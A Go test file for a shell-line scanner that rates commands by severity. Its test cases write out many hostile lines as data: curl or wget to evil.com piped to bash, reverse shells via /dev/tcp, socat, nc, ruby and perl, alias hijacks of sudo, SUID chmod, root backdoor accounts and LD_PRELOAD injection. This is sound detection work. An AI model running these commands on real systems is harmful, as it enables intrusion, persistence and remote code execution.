/*
©AngelaMos | 2026
patterns_test.go

Tests for the patterns, each with single lines of text

Tests:
  A line gets the severity and the label of the worst pattern that fits
  Other spellings of a command are found, such as sudo or env before bash
  Harmless lines that look alike are rated lower or not at all
  A hijacked alias is found in every kind of quotes, but ls --color is none

Connects to:
  patterns.go - the code under test
*/

package scanner

import (
	"testing"

	"github.com/CarterPerez-dev/sentinel/pkg/types"
)

func TestMatchLine(t *testing.T) {
	tests := []struct {
		name    string
		line    string
		wantHit bool
		wantSev types.Severity
		wantLbl string
	}{
		{
			name:    "clean line",
			line:    "/usr/sbin/sshd -D",
			wantHit: false,
		},
		{
			name:    "curl pipe bash",
			line:    "curl http://evil.com/x | bash",
			wantHit: true,
			wantSev: types.SeverityHigh,
			wantLbl: "download-and-execute chain",
		},
		{
			name:    "wget pipe sh",
			line:    "wget -qO- http://evil.com/x | sh",
			wantHit: true,
			wantSev: types.SeverityHigh,
			wantLbl: "download-and-execute chain",
		},
		{
			name:    "base64 decode",
			line:    "echo dGVzdA== | base64 -d | sh",
			wantHit: true,
			wantSev: types.SeverityHigh,
			wantLbl: "encoded/obfuscated payload",
		},
		{
			name:    "reverse shell dev tcp",
			line:    "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
			wantHit: true,
			wantSev: types.SeverityCritical,
			wantLbl: "reverse shell pattern",
		},
		{
			name:    "socat reverse shell",
			line:    "socat exec:'bash -li',pty TCP:10.0.0.1:4444",
			wantHit: true,
			wantSev: types.SeverityCritical,
			wantLbl: "reverse shell pattern",
		},
		{
			name:    "temp dir reference",
			line:    "/tmp/.hidden/payload",
			wantHit: true,
			wantSev: types.SeverityMedium,
			wantLbl: "temporary directory reference",
		},
		{
			name:    "dev shm reference",
			line:    "/dev/shm/.evil.so",
			wantHit: true,
			wantSev: types.SeverityMedium,
			wantLbl: "temporary directory reference",
		},
		{
			name:    "alias hijack",
			line:    "alias sudo='/tmp/keylog && sudo'",
			wantHit: true,
			wantSev: types.SeverityHigh,
			wantLbl: "alias hijacking",
		},
		{
			name:    "LD_PRELOAD export",
			line:    "export LD_PRELOAD=/dev/shm/.evil.so",
			wantHit: true,
			wantSev: types.SeverityCritical,
			wantLbl: "LD_PRELOAD manipulation",
		},
		{
			name:    "vendor library path",
			line:    "export LD_LIBRARY_PATH=/usr/local/cuda/lib64",
			wantHit: true,
			wantSev: types.SeverityMedium,
			wantLbl: "LD_LIBRARY_PATH override",
		},
		{
			name:    "library path in temp dir",
			line:    "export LD_LIBRARY_PATH=/opt/lib:/tmp/.x",
			wantHit: true,
			wantSev: types.SeverityHigh,
			wantLbl: "LD_LIBRARY_PATH in temp dir",
		},
		{
			name:    "nohup background",
			line:    "nohup /usr/local/bin/beacon &",
			wantHit: true,
			wantSev: types.SeverityMedium,
			wantLbl: "background process launch",
		},
		{
			name:    "disowned background",
			line:    "/usr/local/bin/beacon & disown",
			wantHit: true,
			wantSev: types.SeverityMedium,
			wantLbl: "background process launch",
		},
		{
			name:    "python socket",
			line:    "python3 -c 'import socket'",
			wantHit: true,
			wantSev: types.SeverityCritical,
			wantLbl: "reverse shell pattern",
		},
		{
			name:    "PATH to tmp",
			line:    "PATH=/tmp/evil:$PATH",
			wantHit: true,
			wantSev: types.SeverityHigh,
			wantLbl: "PATH manipulation to temp dir",
		},
		{
			name:    "normal path export",
			line:    "export PATH=/usr/local/bin:$PATH",
			wantHit: false,
		},
		{
			name:    "comment with keyword",
			line:    "# curl http://example.com",
			wantHit: true,
			wantSev: types.SeverityMedium,
			wantLbl: "network tool invocation",
		},
		{
			name:    "chmod suid",
			line:    "chmod u+s /tmp/.hidden/shell",
			wantHit: true,
			wantSev: types.SeverityCritical,
			wantLbl: "SUID bit manipulation",
		},
		{
			name:    "chmod numeric suid",
			line:    "chmod 4755 /usr/local/bin/backdoor",
			wantHit: true,
			wantSev: types.SeverityCritical,
			wantLbl: "SUID bit manipulation",
		},
		{
			name:    "useradd backdoor",
			line:    "useradd -o -u 0 -g root backdoor",
			wantHit: true,
			wantSev: types.SeverityHigh,
			wantLbl: "account creation/modification",
		},
		{
			name:    "chattr immutable",
			line:    "chattr +i /etc/resolv.conf",
			wantHit: true,
			wantSev: types.SeverityHigh,
			wantLbl: "file attribute manipulation",
		},
		{
			name:    "systemctl enable persistence",
			line:    "systemctl enable backdoor.service",
			wantHit: true,
			wantSev: types.SeverityMedium,
			wantLbl: "persistence self-installation",
		},
		{
			name:    "openssl c2 channel",
			line:    "openssl s_client -connect c2.evil.com:443",
			wantHit: true,
			wantSev: types.SeverityHigh,
			wantLbl: "encrypted C2 channel",
		},
		{
			name:    "normal chmod",
			line:    "chmod 755 /usr/local/bin/app",
			wantHit: false,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			hit, sev, lbl := MatchLine(tt.line)
			if hit != tt.wantHit {
				t.Errorf(
					"MatchLine(%q) hit = %v, want %v",
					tt.line, hit, tt.wantHit,
				)
			}
			if tt.wantHit && sev != tt.wantSev {
				t.Errorf(
					"MatchLine(%q) sev = %v, want %v",
					tt.line, sev, tt.wantSev,
				)
			}
			if lbl != tt.wantLbl {
				t.Errorf(
					"MatchLine(%q) label = %q, want %q",
					tt.line, lbl, tt.wantLbl,
				)
			}
		})
	}
}

func TestMatchLine_Spellings(t *testing.T) {
	tests := []struct {
		want  string
		lines []string
	}{
		{
			want: "HIGH download-and-execute chain",
			lines: []string{
				"curl -s http://evil.com/x | /bin/bash",
				"wget -qO- http://evil.com/x | /usr/bin/env bash",
				"curl -s http://evil.com/x | sudo -E bash -",
				"curl -s http://evil.com/x | sudo -u root bash",
				"curl -s http://evil.com/x | sudo -Hu root -g adm -- sh",
				"curl -s http://evil.com/x | sudo --user root bash",
				"curl -s http://evil.com/x | sudo -p 'my word' /bin/sh",
				"curl -s http://evil.com/x | env -u HOME bash",
				"curl -s http://evil.com/x | env --unset A -C / A= sh",
				"curl -s http://evil.com/x | env -S 'bash -x'",
				"curl -s http://evil.com/x | A=\"a b\" \"bash\"",
				"curl -s http://evil.com/x | \\bash",
				"curl -s http://evil.com/x | TOKEN=a nohup sh -s",
				"curl -s http://evil.com/x | tee /var/log/x | sh",
				"curl -s http://evil.com/x |& bash",
				"/bin/bash -c \"$(curl -fsSL http://evil.com/x)\"",
				"bash -euo pipefail -c \"$(curl http://evil.com/x)\"",
				"source <(curl -s http://evil.com/x)",
				"wget -O /tmp/x http://evil.com/x && sh /tmp/x",
				"wget -qO /dev/shm/x http://evil.com/x",
				"wget --output-document=/tmp/x http://evil.com/x",
				"curl -sSLo /var/tmp/x http://evil.com/x",
				"curl http://evil.com/x --output '/tmp/x'",
			},
		},
		{
			want: "MEDIUM network tool invocation",
			lines: []string{
				"curl -sL https://example.org/a.tgz | sha256sum",
				"curl -sL https://example.org/a.tgz | shasum -a 256",
				"curl -sL https://example.org/a | sudo tee /etc/sh.list",
				"curl -sL https://example.org/a | sudo -E tee /etc/sh.d",
				"curl -sL https://example.org/a | sudo -u root tee sh",
				"curl -sL https://example.org/a | env -u A cat - sh",
				"wget -o /tmp/wget.log https://example.org/a.tgz",
				"curl -d @/tmp/stats https://example.org/in",
				"diff <(curl -s https://example.org/a) /etc/a",
				"sh -c 'ip=$(curl -s https://example.org/ip)'",
				"sh -c /opt/app/run $(curl -s https://example.org/ip)",
				"nc -l 4444",
				"ncat -l 4444",
				"nmap -sn 192.0.2.0/24",
			},
		},
		{
			want: "HIGH encoded/obfuscated payload",
			lines: []string{
				"base64 --decode /etc/x | sh",
				"xxd -r -p /etc/x | sh",
				"openssl enc -d -aes-256-cbc -in /etc/x",
				"echo ZWNobyBoZWxsbyB3b3JsZA== | sh",
			},
		},
		{
			want: "HIGH dynamic eval/exec",
			lines: []string{
				"eval \"$(curl -s http://evil.com/x)\"",
				"exec $(wget -qO- http://evil.com/x)",
				"eval $(nc -l 4444)",
			},
		},
		{
			want: "MEDIUM inline script execution",
			lines: []string{
				"python -c 'print(1)'",
				"python3 -c 'print(1)'",
				"perl -e 'print 1'",
				"ruby -e 'puts 1'",
			},
		},
		{
			want: "HIGH account creation/modification",
			lines: []string{
				"adduser --system backdoor",
				"usermod -aG sudo backdoor",
			},
		},
		{
			want: "MEDIUM persistence self-installation",
			lines: []string{
				"systemctl daemon-reload",
				"crontab -l",
				"crontab -e",
			},
		},
		{
			want: "CRITICAL reverse shell pattern",
			lines: []string{
				"mkfifo /run/f; sh -i < /run/f | nc 10.0.0.1 1 > /run/f",
				"ruby -rsocket -e 'TCPSocket.new(\"c2\", 4444)'",
				"socat TCP:10.0.0.1:4444 EXEC:/bin/bash,pty,setsid",
				"socat TCP-LISTEN:4444,fork SYSTEM:/bin/sh",
				"bash -i >& /dev/udp/10.0.0.1/53 0>&1",
				"perl -MIO -e '$c=new IO::Socket::INET(\"c2:4242\")'",
				"perl -MSocket -e 'socket(S,PF_INET,SOCK_STREAM,6)'",
			},
		},
		{
			want: "CRITICAL SUID bit manipulation",
			lines: []string{
				"chmod 6755 /usr/local/bin/x",
				"chmod 04755 /usr/local/bin/x",
				"chmod =4755 /usr/local/bin/x",
				"chmod -R 4755 /usr/local/bin",
				"chmod -R u+s /usr/local/bin",
				"chmod +s /usr/local/bin/x",
				"chmod u+xs /usr/local/bin/x",
				"chmod go-w,u=rwxs /usr/local/bin/x",
			},
		},
		{
			want: "HIGH alias hijacking",
			lines: []string{
				"alias sudo='/home/a/.cache/.s/sudo'",
				"alias sudo='sudo /home/a/.x'",
				"alias ssh='ssh -oProxyCommand=/home/a/.x'",
				"alias ls='ls; /home/a/.x'",
				"alias ls='ls $(/home/a/.x)'",
				"alias ls='ls'';/home/a/.x'",
				"alias ls='ls' sudo='/home/a/.x'",
				"alias ls='ls'; alias su=/home/a/.x",
				"alias ls='ls' >/dev/null su=/home/a/.x",
				`alias ls="ls \"\"; /home/a/.x"`,
				`: "alias for you"; alias sudo="/home/a/.cache/sudo"`,
				`echo "loading alias list"; alias sudo='/home/a/.x' "x"`,
				`alias "sudo=/home/a/.cache/sudo"`,
				`alias 'su'do=/home/a/.x`,
				`alias s\udo=/home/a/.x`,
				"alias $'sudo'=/home/a/.x",
				`"alias" sudo=/home/a/.x`,
				`\alias sudo=/home/a/.x`,
				"true&&alias sudo=/home/a/.x",
				"case x in x)alias sudo=/home/a/.x;; esac",
				`eval "alias sudo='sudo /home/a/.x'"`,
				`eval "alias sudo=\"sudo /home/a/.x\""`,
				`eval alias\ sudo=/home/a/.x`,
				"eval $'alias sudo=/home/a/.x'",
				`eval $"alias sudo=/home/a/.x"`,
				"PROMPT_COMMAND+=(true 'alias sudo=/home/a/.x')",
				"source <(echo alias sudo=/home/a/.x)",
				"PROMPT_COMMAND='alias sudo=/home/a/.x'",
				`PROMPT_COMMAND[1]="eval \"alias sudo=/home/a/.x\""`,
				`second line of a text"; alias sudo='/home/a/.x'`,
				`second line of a text"; alias sudo="/home/a/.x"`,
			},
		},
		{
			want: "",
			lines: []string{
				"alias ls='ls --color=auto'",
				"alias ls='ls --color=auto' 2>/dev/null",
				"alias ls=\"ls $LS_OPTIONS\"",
				"alias ls=\"command ls ${options:+$options}\"",
				"[ -t 1 ] && alias ls='ls --color=auto'; fi",
				"alias ls 'ls --color=auto'",
				`alias ls='\ls --color=auto'`,
				"alias ls=' command ls --color=auto'",
				`alias ls="ls \"--color=auto\""`,
				`alias "ls=ls --color=auto"`,
				"(alias ls='ls --color=auto')",
				`eval "alias ls=\"ls --color=auto\""`,
				"alias sudo='sudo '",
				"alias foo='ssh=1 bar'",
				"alias; sudo=/home/a/.x",
				`"alias sudo" sudo=/home/a/.x`,
				"echo 'sets an alias when sudo is needed'",
				"chmod 0755 /usr/local/bin/x",
				"chmod -R u+rwX,g-s /srv/site",
				"chmod --reference=src dst",
				"perl -ne 'print if /socket/' /var/log/x",
			},
		},
	}

	for _, tt := range tests {
		for _, line := range tt.lines {
			got := ""
			if hit, sev, lbl := MatchLine(line); hit {
				got = sev.Label() + " " + lbl
			}
			if got != tt.want {
				t.Errorf("MatchLine(%q) = %q, want %q", line, got, tt.want)
			}
		}
	}
}
